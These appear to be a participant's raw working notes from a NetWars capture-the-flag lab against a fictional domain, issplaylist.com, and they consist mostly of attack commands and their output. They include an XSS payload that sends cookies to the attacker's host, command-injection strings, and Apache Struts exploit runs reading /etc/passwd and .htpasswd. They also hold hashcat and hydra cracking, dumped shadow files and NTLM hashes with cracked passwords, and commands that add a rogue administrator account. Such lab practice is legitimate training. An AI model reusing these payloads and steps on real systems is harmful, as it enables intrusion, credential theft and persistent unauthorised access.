Usernames
prosa@issplaylist.com
tomcat

Passwords:
Speed0fsound
Carolina1
Jasmine1
spacestation
dr0wSSaP
tacmot
Carolina1
Jasmine1
D4taD0wnload
Sharks21

http://cam.issplaylist.com - admin/admin


***


IPs:

Local Host: 10.142.148.6

issplaylist.com - 10.142.146.10

ns1.sunsetisp.com - 10.142.147.5

orders.issplaylist.com - 10.142.146.30

songs.issplaylist.com - 10.142.146.70

support.issplaylist.com - 10.142.146.50

ops.issplaylist.com - 10.142.145.110

stor.issplaylist.com - 10.142.145.120


***


DNS:
dig +short @10.142.147.5 AXFR issplaylist.com
issplaylist.com. root.issplaylist.com. 2022112801 3600 900 604800 86400
ns1.sunsetisp.com.
10.142.146.10
10 mail.issplaylist.com.
"NetWars{ReconRewards}"
10.142.145.130
10.142.145.170
10.142.145.150
10.142.147.40
10.142.145.110
10.142.146.30
10.142.146.20
10.142.145.160
10.142.146.70
10.142.145.120
10.142.146.50
10.142.146.10
issplaylist.com. root.issplaylist.com. 2022112801 3600 900 604800 86400

Camera
dig +short @10.142.147.5 A cam.issplaylist.com
10.142.145.170

***


Web Vulns:


    Cross-Site Scripting: Josh<script>alert(1);</script>
    SQL Injection: Josh'
    Command Injection: Josh; id; ls
    Remote File Include: http://www.clippedbin.com
    Local File IncludeI: /etc/passwd

'':!--"<XSS>=&{()}

<script>alert(1);</script>


***


<script>document.location='http://10.142.148.6:8080/?'+document.cookie;</script>
"wwwlogincookie": "0f186582606b62965d90e772e76a8a5620b11af9"

document.cookie="wwwlogincookie=0f186582606b62965d90e772e76a8a5620b11af9"
curl -b wwwlogincookie=0f186582606b62965d90e772e76a8a5620b11af9 "http://www.issplaylist.com/admin.html"


***


Webpage enumeration:
nmap --script=http-enum www.issplaylist.com

| http-enum: 
|   /admin.html: Possible admin folder
|_  /README.txt: Interesting, a readme.

http://www.issplaylist.com/admin.html


nmap --script=http-enum orders.issplaylist.com

/robots.txt

# NetWars{UsefulRecon}
User-agent: *
Disallow: docs
Disallow: host-manager
Disallow: examples
Disallow: manager
Disallow: struts2-showcase-2.3.14
Disallow: /showcase/help.action
Disallow: showcase


***


Apache Struts CVE: CVE-2018-11776

exploit/multi/http/struts2_namespace_ognl

python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'cat /etc/passwd'

python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'cat /opt/tomcat/webapps/ROOT/Flag.txt'

> .htpasswd
> Flag.txt
> RELEASE-NOTES.txt
> WEB-INF
> asf-logo-wide.svg
> bg-button.png
> bg-middle.png
> bg-nav-item.png
> bg-nav.png
> bg-upper.png
> css
> favicon.ico
> fonts
> index.html
> index.jsp
> logo.png
> robots.txt
> tomcat-power.gif
> tomcat.css
> tomcat.gif
> tomcat.png
> tomcat.svg
> webfonts



python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'ls -a /opt/tomcat/webapps/ROOT'
python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'cat /opt/tomcat/webapps/ROOT/.htpasswd'

# NetWars{WebPasswordHashes}
tomcat:$apr1$d576nE7M$UK.ZbyzeReAsq0cdrk2yP/


***

hashcat Desktop/iss.hashes --identify

      # | Name                                                | Category
  ======+=====================================================+======================================
   1600 | Apache $apr1$ MD5, md5apr1, MD5 (APR)               | FTP, HTTP, SMTP, LDAP Server


hashcat -a 0 -m 1600 Desktop/iss.hashes /usr/share/wordlists/passwords.txt

$apr1$d576nE7M$UK.ZbyzeReAsq0cdrk2yP/:tacmot


***

**sudo -l**
Matching Defaults entries for tomcat on c3cf8ea958d7:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User tomcat may run the following commands on c3cf8ea958d7:
    (root) NOPASSWD: /bin/chmod, /bin/chown, /bin/chgrp


***

cat /etc/shadow
root:$1$MSizuWec$HYoBof/D0uPC/hJ6VgleS0:0:99999:7::NetWars{ShadowSuccess}:
daemon:*:18198:0:99999:7:::
bin:*:18198:0:99999:7:::
sys:*:18198:0:99999:7:::
sync:*:18198:0:99999:7:::
games:*:18198:0:99999:7:::
man:*:18198:0:99999:7:::
lp:*:18198:0:99999:7:::
mail:*:18198:0:99999:7:::
news:*:18198:0:99999:7:::
uucp:*:18198:0:99999:7:::
proxy:*:18198:0:99999:7:::
www-data:*:18198:0:99999:7:::
backup:*:18198:0:99999:7:::
list:*:18198:0:99999:7:::
irc:*:18198:0:99999:7:::
gnats:*:18198:0:99999:7:::
sshd:*:18198:0:99999:7:::
nobody:*:18198:0:99999:7:::
_apt:*:18198:0:99999:7:::
messagebus:*:18206:0:99999:7:::
tomcat:$1$E7pgiceU$cttdPDI5AkzsQN5nfDCF.1:18206:0:99999:7:::
jorestes:$1$yMOrG0sS$Zvu186yAgemOr9dD/bjQn1:18204:0:99999:7:::
pemma:$1$xILuqV5/$p5IpFlNopnhlkGC/ElSXR0:18204:0:99999:7:::
cghislaine:$1$xILuqV5/$p5IpFlNopnhlkGC/ElSXR0:18204:0:99999:7:::
asayaka:$1$NdTXicah$q8l7OLDBc11QqRX9NTbrc0:18204:0:99999:7:::

hashcat Desktop/passcrack.hashes --identify
The following hash-mode match the structure of your input hash:

      # | Name                                                | Category
  ======+=====================================================+======================================
    500 | md5crypt, MD5 (Unix), Cisco-IOS $1$ (MD5)           | Operating System

jorestes - Carolina1

pemma - spacestation


***


sqlmap -u "http://pls.issplaylist.com/index.php?search=rock"

hashcat -a 0 -m 100 Desktop/passcrack.hashes /usr/share/wordlists/passwords.txt

epreston - spacestation

jorestes - Carolina1


***

nmap -sV songs.issplaylist.com 
PORT    STATE SERVICE       VERSION
80/tcp  open  http          Microsoft IIS httpd 10.0
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?
Service Info: OS: Windows; CPE: cpe:/o:microsoft:window

nmap --script=http-enum songs.issplaylist.com

/robots.txt
# NetWars{NoRobotsAllowedHere}
User-agent: *
Disallow: /128


    **
    &&
    ;;
    !!
    ''
    ((
    ]]

128 && ping 8.8.8.8
Directory of c:\InetPub\songs.issplaylist.com\wwwroot

12/11/2024  01:49 AM    <DIR>          .

12/11/2024  01:49 AM    <DIR>          ..

12/09/2024  01:18 AM    <DIR>          128

12/09/2024  01:18 AM    <DIR>          css

01/01/2049  12:00 AM                21 F-L-A-G.txt

01/01/2049  12:00 AM            32,038 favicon.ico

12/09/2024  01:18 AM    <DIR>          images

12/09/2024  01:18 AM    <DIR>          js

12/09/2024  01:18 AM    <DIR>          lib

12/11/2024  01:49 AM                 0 output.txt

01/01/2049  12:00 AM                59 robots.txt

128 && type c:\InetPub\songs.issplaylist.com\wwwroot\F-L-A-G.txt

128 && ver
Microsoft Windows [Version 10.0.17763.3287]

128 && net share

Share name   Resource                        Remark



-------------------------------------------------------------------------------

C$           C:\                             Default share                     

IPC$                                         Remote IPC                        

ADMIN$       C:\Windows                      Remote Admin                      

Submissions  C:\Users\Administrator\Documents\Submissions

net user /add josh Password1

net localgroup administrators josh /add

smbclient -U <username> //songs.issplaylist.com/Submissions -m SMB3 

Songs PC Administrator - dr0wSSap

***
nmap -sV support.issplaylist.com
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
2430

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

***
nmap ops.issplaylist.com
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.5
22/tcp    open  ssh     Dropbear sshd 2024.86 (protocol 2.0)
10000/tcp open  http    MiniServ 1.910 (Webmin httpd)

Webmin 1.920 - Unauthenticated Remote Code Execution (Metasploit)

find / -name "flag.txt" 2>/dev/null


cat /etc/webmin/miniserv.users
admin:$1$91267925$T9jKMnC2/uWqYw6KRUViB1:::::::

# | Name                                                | Category
  ======+=====================================================+======================================
    500 | md5crypt, MD5 (Unix), Cisco-IOS $1$ (MD5)           | Operating System

hashcat -a 0 -m 500 Desktop/passcrack.hashes /usr/share/wordlists/passwords.txt

$1$91267925$T9jKMnC2/uWqYw6KRUViB1:Jasmine1  

hydra -t 4 -l rlucian -P Desktop/passwordclibs.txt ssh://ops.issplaylist.com

Jasmine1

NetWars{GoodGuessBadPassword}

ftpacctng:$1$a5i6x/uH$gI.zL.wOfKoeMnqm3Q8wF.:18204:0:99999:7:::

     # | Name                                                | Category
  ======+=====================================================+======================================
    500 | md5crypt, MD5 (Unix), Cisco-IOS $1$ (MD5)           | Operating System

hashcat -a 0 -m 500 Desktop/passcrack.hashes /usr/share/wordlists/passwords.txt


find / -name "ftpacctng" 2>/dev/null

sudo tcpdump -i eth0 'tcp port 21' -vv -A

D4taD0wnload

***
smbclient -L 10.142.145.120 -U "IP\rlucian"  -m SMB2
Jasmine1

smbclient -U "IP\rlucian" //stor.issplaylist.com/STOR -m SMB2

Don't forget to set SMBDomain flag

***
Nmap scan report for dc1.issplaylist.com (10.142.145.150)
Host is up (0.040s latency).
Not shown: 988 closed ports
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Microsoft DNS
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-12-12 21:09:48Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: issplaylist.com0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: issplaylist.com0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Hashdump from IP stor server
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9953caea59972ee628e4210e8c0df890:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::


***
Get-Service

prosa has logged into the DC and is not part of the Tech team

Administrator:500:aad3b435b51404eeaad3b435b51404ee:9953caea59972ee628e4210e8c0df890:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:87e750e81266b7ae8a3144234801a7aa:::
beva:1111:aad3b435b51404eeaad3b435b51404ee:481b68a3ddf2e0e665b7d2164f3bd130:::
fgrant:1116:aad3b435b51404eeaad3b435b51404ee:954f889e4041cadc39f7fe8d3a399889:::
prosa:1121:aad3b435b51404eeaad3b435b51404ee:9d5c7d52a9fe6adad03db7a4613937d6:::
ghajsson:1122:aad3b435b51404eeaad3b435b51404ee:0b2953877a9de212457c130b9a89d2ef:::
lrenate:1124:aad3b435b51404eeaad3b435b51404ee:37ad381e04859c49357263de296ceba1:::
jorestes:1125:aad3b435b51404eeaad3b435b51404ee:e11964d9d31bc9dc34d5e6eaef6e0b06:::
rlucian:1126:aad3b435b51404eeaad3b435b51404ee:f6008a80f4dd0a24c0e4ef8d9fd65cdd:::
hrio:1127:aad3b435b51404eeaad3b435b51404ee:20bcab87f756de9a2a54f06c42fda949:::
rogechukwukama:1128:aad3b435b51404eeaad3b435b51404ee:559a9308bfb3bd3c629660d899af2750:::
ayoshie:1129:aad3b435b51404eeaad3b435b51404ee:02d12c843ed48a432747b9d27cd63370:::
rkaede:1130:aad3b435b51404eeaad3b435b51404ee:9da0cee398996be5a26ff9a04ec3af75:::
asayaka:1131:aad3b435b51404eeaad3b435b51404ee:c6c30bb3007aec6f62bf9e119428d881:::
alucasta:1132:aad3b435b51404eeaad3b435b51404ee:c4ff9bf28b8d37ed63adc341e8318a8b:::
jviktoria:1133:aad3b435b51404eeaad3b435b51404ee:753342c738814b573a27aaf07ec7562f:::
ejonah:1134:aad3b435b51404eeaad3b435b51404ee:d7a862a131a9c684cd6ec8bc653a456b:::
tamando:1136:aad3b435b51404eeaad3b435b51404ee:fdaa0930505604b22ba0e9f2f9c6646e:::
cghislaine:1138:aad3b435b51404eeaad3b435b51404ee:fdaa0930505604b22ba0e9f2f9c6646e:::
pemma:1140:aad3b435b51404eeaad3b435b51404ee:fdaa0930505604b22ba0e9f2f9c6646e:::
aruben:1142:aad3b435b51404eeaad3b435b51404ee:fdaa0930505604b22ba0e9f2f9c6646e:::
ops:1143:aad3b435b51404eeaad3b435b51404ee:874c8c65f5af1467a6c2fd6a0e5b2ea4:::
DC1$:1008:aad3b435b51404eeaad3b435b51404ee:47287ccc0f42837946f1bf36fb5eb00f:::
STOR$:1144:aad3b435b51404eeaad3b435b51404ee:1b79d4bf0dcb6b9c7c8177617efba695:::

prosa:1121:aad3b435b51404eeaad3b435b51404ee:9d5c7d52a9fe6adad03db7a4613937d6:::

9d5c7d52a9fe6adad03db7a4613937d6

prosa password: Sharks21


***
Sunset ISP

mail.issplaylist.com

prosa@sunsetisp.com

prosa@issplaylist.com

josh

password123

Nmap scan report for caffe.issplaylist.com (10.142.145.130)
Host is up (0.037s latency).
Not shown: 999 closed ports
PORT      STATE SERVICE
11111/tcp open  vce

nc 10.142.145.130 11111

97 Connectivity

4 ping test

8.8.8.8 && ls


